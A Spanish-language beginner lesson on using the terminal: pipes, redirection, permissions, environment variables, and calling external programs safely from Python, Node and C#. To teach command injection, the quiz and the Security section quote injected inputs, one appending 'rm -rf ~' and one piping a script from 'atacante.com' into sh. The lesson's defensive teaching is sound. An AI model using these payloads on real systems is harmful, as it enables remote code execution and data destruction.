---
id: fundamentos-terminal-basica
titulo: La terminal sin miedo, de tu primer cd a tu primer pipe
area: fundamentos
nivel: jr
orden: 1
minutos: 40
resumen: Aprende a moverte por el sistema de archivos, encadenar comandos con pipes, redirigir salidas, entender permisos y usar variables de entorno. Al final podrás analizar un log real en segundos y ejecutar comandos desde Python, Node y C# sin abrir huecos de seguridad.
escenario: "App de domicilios: 2 GB de logs y una pregunta urgente del gerente"
tags: [terminal, bash, shell, pipes, permisos, variables-de-entorno]
requisitos: []
glosario:
  - termino: Shell
    definicion: Programa que lee lo que escribes (comandos), los interpreta y los ejecuta. Bash y Zsh son los más comunes en Linux y macOS.
  - termino: Pipe
    definicion: "El operador | que conecta la salida de un comando con la entrada del siguiente, sin archivos intermedios."
  - termino: stdout / stderr
    definicion: Los dos canales de salida de un programa. stdout (1) es la salida normal; stderr (2) es para errores y diagnósticos.
  - termino: Variable de entorno
    definicion: Par nombre=valor que un proceso hereda de quien lo lanzó. Se usa para configuración y secretos sin escribirlos en el código.
  - termino: Código de salida
    definicion: Número que devuelve un programa al terminar. 0 significa éxito; cualquier otro valor, error.
quiz:
  - pregunta: ¿Qué hace el comando `grep ERROR app.log | wc -l`?
    opciones: ["Borra las líneas con ERROR", "Cuenta cuántas líneas de app.log contienen ERROR", "Copia app.log a un archivo llamado wc", "Muestra las 10 primeras líneas con ERROR"]
    correcta: 1
    explicacion: grep filtra las líneas que contienen ERROR y el pipe se las pasa a wc -l, que cuenta líneas.
  - pregunta: "Tienes un archivo .env con secretos. ¿Qué permiso es el adecuado?"
    opciones: ["777", "644", "600", "755"]
    correcta: 2
    explicacion: "600 = el dueño lee y escribe; nadie más puede ni leerlo. 644 deja que cualquier usuario del servidor lo lea."
  - pregunta: ¿Cuál es la diferencia entre `>` y `>>`?
    opciones: ["Ninguna", "> sobrescribe el archivo; >> agrega al final", "> agrega al final; >> sobrescribe", "> redirige errores y >> la salida normal"]
    correcta: 1
    explicacion: Con > el archivo se vacía antes de escribir. Con >> se conserva y se agrega al final. Confundirlos es una forma clásica de perder un log.
  - pregunta: "Desde Python necesitas ejecutar `ping` con un host que escribió el usuario. ¿Cuál es la forma segura?"
    opciones: ["subprocess.run(f'ping -c 1 {host}', shell=True)", "os.system('ping -c 1 ' + host)", "subprocess.run(['ping', '-c', '1', host]) tras validar host", "eval('ping ' + host)"]
    correcta: 2
    explicacion: "Pasar los argumentos como lista evita que un shell interprete caracteres como ; o $(...). Con shell=True, un host como '8.8.8.8; rm -rf ~' ejecuta un segundo comando."
---

## La idea

La terminal es como hablar por radio con el sistema operativo: en vez de buscar botones, **dices exactamente lo que quieres** y el sistema te responde. Al principio parece más lento que hacer clic, pero cuando tienes que buscar un error entre millones de líneas de log, en un servidor que no tiene pantalla, la terminal es la única herramienta que tienes y es muchísimo más rápida.

Piensa en los comandos como **piezas de Lego pequeñas**: cada una hace una sola cosa bien (`grep` filtra, `sort` ordena, `wc` cuenta). La magia está en encajarlas con un tubo (`|`) para que la salida de una sea la entrada de la otra.

## Cómo funciona

### Qué pasa cuando escribes un comando

```mermaid
flowchart LR
    T[Tú escribes: ls -la /var/log] --> S[Shell: bash o zsh]
    S -->|separa palabras, expande variables y comodines| B{¿Es un comando interno?}
    B -->|sí: cd, export, echo| I[El shell lo ejecuta]
    B -->|no| P[Busca el programa en las carpetas de PATH]
    P --> E[Crea un proceso nuevo y lo ejecuta]
    E --> R[Salida en stdout/stderr + código de salida]
```

- **Comando**: el programa (`ls`).
- **Opciones o flags**: modifican el comportamiento (`-l` formato largo, `-a` incluir ocultos).
- **Argumentos**: sobre qué actúa (`/var/log`).

### Moverte por el sistema de archivos

| Comando | Qué hace | Ejemplo |
|---|---|---|
| `pwd` | Muestra en qué carpeta estás | `pwd` → `/home/ana/proyectos` |
| `ls -la` | Lista archivos, incluidos ocultos, con permisos y tamaño | `ls -la src/` |
| `cd` | Cambia de carpeta | `cd ..` (subir), `cd ~` (tu home), `cd -` (volver a la anterior) |
| `mkdir -p` | Crea carpetas (y las intermedias) | `mkdir -p app/rutas` |
| `cp`, `mv` | Copia, mueve o renombra | `mv viejo.py nuevo.py` |
| `rm` | Borra (no hay papelera) | `rm archivo.txt`, `rm -r carpeta/` |
| `cat`, `less` | Ver contenido; `less` permite paginar y buscar con `/` | `less app.log` |
| `head`, `tail` | Primeras / últimas líneas | `tail -f app.log` sigue el archivo en vivo |
| `find` | Busca archivos por nombre, tamaño, fecha | `find . -name "*.py" -mtime -1` |
| `grep` | Busca texto dentro de archivos | `grep -rn "TODO" src/` |

::: cuidado
`rm -rf` no pregunta y no hay papelera. Antes de borrar con comodines, ejecuta primero `ls` con el mismo patrón para ver qué se va a borrar.
:::

### Rutas absolutas y relativas

- **Absoluta**: empieza por `/` y no depende de dónde estés: `/home/ana/app/main.py`.
- **Relativa**: parte de la carpeta actual: `app/main.py`, `../config.yaml`.
- `.` es la carpeta actual, `..` la de arriba y `~` tu carpeta personal.

### Los tres canales: stdin, stdout y stderr

Todo proceso nace con tres "tuberías" abiertas:

| Número | Nombre | Para qué |
|---|---|---|
| 0 | stdin | Lo que el programa lee (teclado o un pipe) |
| 1 | stdout | Salida normal |
| 2 | stderr | Errores y avisos |

Separar stdout y stderr permite, por ejemplo, guardar los resultados en un archivo y seguir viendo los errores en pantalla.

### Redirecciones

```bash
comando > salida.txt        # stdout a un archivo (lo sobrescribe)
comando >> salida.txt       # stdout al final del archivo (agrega)
comando 2> errores.txt      # solo stderr a un archivo
comando > todo.txt 2>&1     # stdout y stderr al mismo archivo
comando < entrada.txt       # el archivo entra como stdin
comando 2> /dev/null        # descarta los errores (úsalo con criterio)
```

`2>&1` se lee "manda el canal 2 al mismo sitio que el canal 1". El orden importa: primero rediriges stdout y luego le dices a stderr que lo siga.

### Pipes: encadenar herramientas pequeñas

```bash
# ¿Cuáles son las 5 IPs que más peticiones hicieron hoy?
cat access.log | awk '{print $1}' | sort | uniq -c | sort -rn | head -5
```

Línea por línea:

1. `cat access.log` imprime el archivo.
2. `awk '{print $1}'` se queda con la primera columna (la IP).
3. `sort` ordena las IPs para que las iguales queden juntas.
4. `uniq -c` cuenta repeticiones consecutivas.
5. `sort -rn` ordena por número, de mayor a menor.
6. `head -5` deja solo las 5 primeras.

### Códigos de salida y encadenar con condiciones

Cada comando termina con un número: `0` es éxito. Lo ves con `echo $?`.

```bash
npm test && npm run build    # build solo si los tests pasaron
mkdir datos || echo "ya existía"   # el echo solo corre si mkdir falló
comando1 ; comando2           # corre ambos, pase lo que pase
```

### Permisos

```bash
$ ls -l
-rw-r--r--  1 ana  staff   512 nov 27 10:00 main.py
-rwx------  1 ana  staff   204 nov 27 10:00 deploy.sh
drwxr-xr-x  3 ana  staff    96 nov 27 10:00 app
```

El bloque `-rw-r--r--` se divide en: tipo (`-` archivo, `d` carpeta) y tres tríos de permisos para **dueño**, **grupo** y **otros**. `r` = leer (4), `w` = escribir (2), `x` = ejecutar (1).

| Octal | Significado | Uso típico |
|---|---|---|
| `600` | Dueño lee/escribe, nadie más | `.env`, llaves privadas SSH |
| `644` | Dueño escribe, todos leen | Código, archivos de configuración no secretos |
| `700` | Solo el dueño, incluida ejecución | Scripts personales, `~/.ssh` |
| `755` | Todos leen y ejecutan, solo el dueño escribe | Binarios, carpetas públicas |
| `777` | Todos hacen todo | **Casi nunca** es la respuesta correcta |

```bash
chmod 600 .env            # solo yo leo el .env
chmod +x scripts/deploy.sh   # lo hago ejecutable
sudo chown app:app /srv/miapi   # cambia dueño y grupo
```

### Variables de entorno

Son la forma estándar de configurar un backend sin tocar el código: la URL de la base de datos, el puerto, una API key.

```bash
echo $HOME                     # leer una variable
export PORT=8000               # definirla para esta sesión y sus hijos
DATABASE_URL=postgres://localhost/dev python main.py   # solo para este comando
env | grep -i port             # ver las variables que contienen "port"
echo $PATH                     # carpetas donde el shell busca programas
```

Un proceso **hereda** una copia de las variables de su padre. Si cambias una variable dentro de tu programa, no cambia la del shell que lo lanzó.

## Implementación

En backend a menudo necesitas ejecutar un programa externo desde tu código: convertir un PDF, llamar a `ffmpeg`, ejecutar `git`. La regla de oro: **pasa los argumentos como lista, nunca construyas un string para un shell**. Así ningún carácter especial (`;`, `|`, `$( )`) se interpreta.

Este ejemplo ejecuta `grep -c` para contar errores en un log y lee la ruta del log desde una variable de entorno.

::: code
```python herramientas/contar_errores.py
# Python 3.13+: solo librería estándar
import os
import subprocess
from pathlib import Path

# 1. Leemos la ruta del log desde una variable de entorno, con un valor por defecto.
ruta_log = Path(os.environ.get("RUTA_LOG", "logs/app.log"))


def contar(patron: str) -> int:
    # 2. Pasamos los argumentos como LISTA: no hay shell de por medio.
    #    "--" indica a grep que lo que sigue ya no son opciones (por si el patrón empieza con "-").
    resultado = subprocess.run(
        ["grep", "-c", "--", patron, str(ruta_log)],
        capture_output=True,  # guardamos stdout y stderr en vez de imprimirlos
        text=True,            # los recibimos como str y no como bytes
        timeout=30,           # nunca esperes para siempre a un proceso externo
    )
    # 3. grep devuelve 0 si encontró algo, 1 si no encontró nada y 2 si hubo error.
    if resultado.returncode == 2:
        raise RuntimeError(f"grep falló: {resultado.stderr.strip()}")
    return int(resultado.stdout.strip() or 0)


if __name__ == "__main__":
    print(f"Errores: {contar('ERROR')}")
    print(f"Timeouts de pago: {contar('payment_timeout')}")
```
```ts herramientas/contarErrores.ts
// Node.js 24 LTS: solo módulos nativos. Ejecuta con: node herramientas/contarErrores.ts (Node 24 ejecuta TypeScript sin compilar)
import { execFile } from 'node:child_process'
import { promisify } from 'node:util'

const execFileAsync = promisify(execFile)

// 1. Ruta del log desde una variable de entorno, con valor por defecto.
const rutaLog = process.env.RUTA_LOG ?? 'logs/app.log'

async function contar(patron: string): Promise<number> {
  try {
    // 2. execFile NO usa shell: cada elemento del arreglo es un argumento literal.
    const { stdout } = await execFileAsync('grep', ['-c', '--', patron, rutaLog], {
      timeout: 30_000, // milisegundos
    })
    return Number(stdout.trim())
  } catch (err) {
    // 3. execFile lanza error si el código de salida no es 0.
    //    Para grep, 1 = "no encontré nada", que para nosotros es simplemente 0 coincidencias.
    const e = err as { code?: number; stderr?: string }
    if (e.code === 1) return 0
    throw new Error(`grep falló: ${e.stderr ?? String(err)}`)
  }
}

console.log(`Errores: ${await contar('ERROR')}`)
console.log(`Timeouts de pago: ${await contar('payment_timeout')}`)
```
```csharp Herramientas/ContarErrores.cs
// .NET 10: aplicación de consola, sin paquetes extra.
using System.Diagnostics;

// 1. Ruta del log desde una variable de entorno, con valor por defecto.
var rutaLog = Environment.GetEnvironmentVariable("RUTA_LOG") ?? "logs/app.log";

Console.WriteLine($"Errores: {await Contar("ERROR")}");
Console.WriteLine($"Timeouts de pago: {await Contar("payment_timeout")}");

async Task<int> Contar(string patron)
{
    // 2. ArgumentList agrega cada argumento por separado y con el escape correcto.
    //    UseShellExecute = false: no pasa por ningún shell.
    var info = new ProcessStartInfo("grep")
    {
        RedirectStandardOutput = true,
        RedirectStandardError = true,
        UseShellExecute = false,
    };
    foreach (var arg in new[] { "-c", "--", patron, rutaLog })
        info.ArgumentList.Add(arg);

    using var proceso = Process.Start(info)!;
    using var cts = new CancellationTokenSource(TimeSpan.FromSeconds(30));

    // Leemos stdout y stderr a la vez: si leyéramos uno tras otro y el proceso
    // llenara el buffer del segundo, ambos se quedarían esperando (deadlock).
    var salidaTask = proceso.StandardOutput.ReadToEndAsync(cts.Token);
    var erroresTask = proceso.StandardError.ReadToEndAsync(cts.Token);
    await proceso.WaitForExitAsync(cts.Token);
    var salida = await salidaTask;
    var errores = await erroresTask;

    // 3. grep: 0 = encontró, 1 = no encontró, 2 = error.
    if (proceso.ExitCode == 2)
        throw new InvalidOperationException($"grep falló: {errores.Trim()}");
    return int.TryParse(salida.Trim(), out var n) ? n : 0;
}
```
:::

::: tip ¿Y si no necesito un programa externo?
Para contar líneas de un archivo no hace falta `grep`: los tres lenguajes leen archivos línea por línea sin cargar todo en memoria. Ejecuta procesos externos solo cuando la herramienta no exista en tu lenguaje o sea mucho mejor (ffmpeg, pg_dump, ImageMagick).
:::

### Un `.env` para desarrollo local

```bash .env
# Nunca se sube a git (debe estar en .gitignore)
DATABASE_URL=postgresql://app:app@localhost:5432/domicilios
RUTA_LOG=logs/app.log
PAGOS_API_KEY=cambia-esto-en-local
```

```bash
chmod 600 .env                 # solo tu usuario puede leerlo
set -a; source .env; set +a    # exporta todas las variables del archivo a la sesión
python herramientas/contar_errores.py
```

## Escenario real

**Startup de domicilios en Bogotá, 15.000 pedidos diarios.** Un viernes a las 7 p. m. el gerente escribe al canal: "¿Cuántos pedidos fallaron hoy por la pasarela PSE y desde qué hora?". El dashboard no tenía esa métrica. Lo único que había era `/var/log/domicilios/api.log`, de 2 GB, con líneas como:

```text
2026-11-27T18:42:10Z INFO  order_id=88123 status=paid method=nequi ms=412
2026-11-27T18:42:11Z ERROR order_id=88124 status=failed method=pse reason=payment_timeout ms=30001
```

Ana, desarrolladora junior, entró al servidor por SSH y respondió en cuatro minutos:

```bash
# 1. ¿Cuántos fallos de PSE hoy? (grep no carga el archivo en memoria: lo recorre en streaming)
grep '^2026-11-27' /var/log/domicilios/api.log \
  | grep 'status=failed' | grep 'method=pse' | wc -l
# 1384

# 2. ¿Por qué motivo? Agrupamos por el campo reason=...
grep '^2026-11-27' /var/log/domicilios/api.log \
  | grep 'status=failed' | grep 'method=pse' \
  | grep -o 'reason=[a-z_]*' | sort | uniq -c | sort -rn
#  1291 reason=payment_timeout
#    93 reason=insufficient_funds

# 3. ¿Desde qué hora? Contamos fallos por hora (los caracteres 12 y 13 son la hora)
grep '^2026-11-27' /var/log/domicilios/api.log \
  | grep 'reason=payment_timeout' | cut -c12-13 | sort | uniq -c
#    4 16
#  611 17
#  676 18

# 4. Guardamos la evidencia para el reporte, con permisos restrictivos
grep 'reason=payment_timeout' /var/log/domicilios/api.log > ~/pse_timeouts.txt
chmod 600 ~/pse_timeouts.txt
```

Con eso el equipo vio que los timeouts empezaron a las 5 p. m. Revisaron un despliegue de esa hora: alguien había cambiado `PSE_TIMEOUT_MS` de `30000` a `3000` en las variables de entorno. Se revirtió el valor, se reiniciaron los procesos y se agregó una alerta sobre la tasa de `payment_timeout`.

Lección aprendida por el equipo: los pipes respondieron en minutos, pero la pregunta debió estar en una métrica. Lo verás en [logging estructurado](#/leccion/calidad-logging-estructurado).

## Cuándo usarlo y cuándo no

::: usar
- Para explorar y responder preguntas puntuales sobre logs, archivos y procesos.
- Para automatizar tareas repetitivas de tu máquina (crear carpetas, renombrar, preparar datos).
- Para trabajar en servidores remotos donde no hay interfaz gráfica.
- Para ejecutar herramientas externas desde tu backend, siempre con argumentos en lista.
:::

::: evitar
- Como sustituto de métricas y dashboards: si la pregunta se repite, conviértela en una métrica.
- Para lógica de negocio compleja: un script de 300 líneas de bash es difícil de probar; pásalo a Python, Node o C#.
- Para construir comandos concatenando texto que viene del usuario (inyección de comandos).
:::

| Necesidad | Herramienta de terminal | Alternativa en código |
|---|---|---|
| Buscar texto | `grep`, `rg` (ripgrep) | Leer línea a línea y filtrar |
| Contar / agrupar | `sort \| uniq -c` | `Counter` / `Map` / `GroupBy` |
| JSON | `jq` | `json`, `JSON.parse`, `System.Text.Json` |
| Columnas | `awk`, `cut` | `split()` |

## Errores comunes

- **Usar `>` cuando querías `>>`.** Sobrescribiste el archivo. Si lo que quieres es agregar, usa `>>`; si quieres protegerte, activa `set -o noclobber` en tu shell.
- **No poner comillas a variables con espacios.** `rm $ARCHIVO` con `ARCHIVO="mi reporte.pdf"` intenta borrar `mi` y `reporte.pdf`. Escribe siempre `"$ARCHIVO"`.
- **`chmod 777` para "arreglar" un error de permisos.** Arreglas el síntoma y abres el archivo a todo el servidor. Averigua qué usuario ejecuta el proceso (`ps -o user= -p <pid>`) y dale permisos solo a él.
- **Abrir un log de 2 GB con `cat` o con un editor.** Usa `less`, `tail`, `grep` o `head`, que leen en streaming.
- **Olvidar que `cd` en un script no cambia la carpeta de tu terminal.** El script corre en un proceso hijo; su `cd` muere con él.
- **Ignorar el código de salida.** `comando; siguiente` corre `siguiente` aunque `comando` haya fallado. Usa `&&` cuando el segundo depende del primero.

## Seguridad

::: peligro Inyección de comandos
`subprocess.run(f"convert {nombre_archivo} salida.png", shell=True)` con un nombre como `x.jpg; curl atacante.com/s.sh | sh` ejecuta el script del atacante en tu servidor. Usa **siempre** listas de argumentos (`subprocess.run([...])`, `execFile`, `ArgumentList`), valida la entrada contra una lista blanca y pon `--` antes de argumentos que vienen de afuera. Más en [inyecciones](#/leccion/seguridad-inyecciones-xss).
:::

::: peligro Secretos en el historial
`export PAGOS_API_KEY=sk_live_...` escrito a mano queda guardado en `~/.bash_history` o `~/.zsh_history`. Carga los secretos desde un archivo con permisos `600` o desde un gestor de secretos (ver [secretos](#/leccion/seguridad-secretos)). En bash, un comando que empieza con espacio no se guarda si `HISTCONTROL=ignorespace`.
:::

- No ejecutes `curl https://... | sh` de sitios que no controlas sin leer antes el script.
- Usa `sudo` solo para el comando que lo necesita, no abras una sesión entera como `root`.
- Los argumentos de un proceso son visibles para otros usuarios con `ps aux`: nunca pases contraseñas como argumento (`--password=...`); usa variables de entorno o archivos.

## Checklist

- [ ] Sé moverme con `cd`, `ls -la`, `pwd` y usar rutas absolutas y relativas.
- [ ] Resolví una pregunta sobre un log combinando `grep`, `sort`, `uniq -c` y `head` con pipes.
- [ ] Mi archivo `.env` tiene permisos `600` y está en `.gitignore`.
- [ ] Ejecuté un comando externo desde mi lenguaje pasando los argumentos como lista y con timeout.
- [ ] Revisé mi historial de shell (`history | grep -i key`) y no tiene secretos.

## Para profundizar

- [GNU Bash Reference Manual](https://www.gnu.org/software/bash/manual/bash.html)
- [Python: módulo subprocess](https://docs.python.org/3/library/subprocess.html)
- [Node.js: child_process](https://nodejs.org/api/child_process.html)
- [OWASP: OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
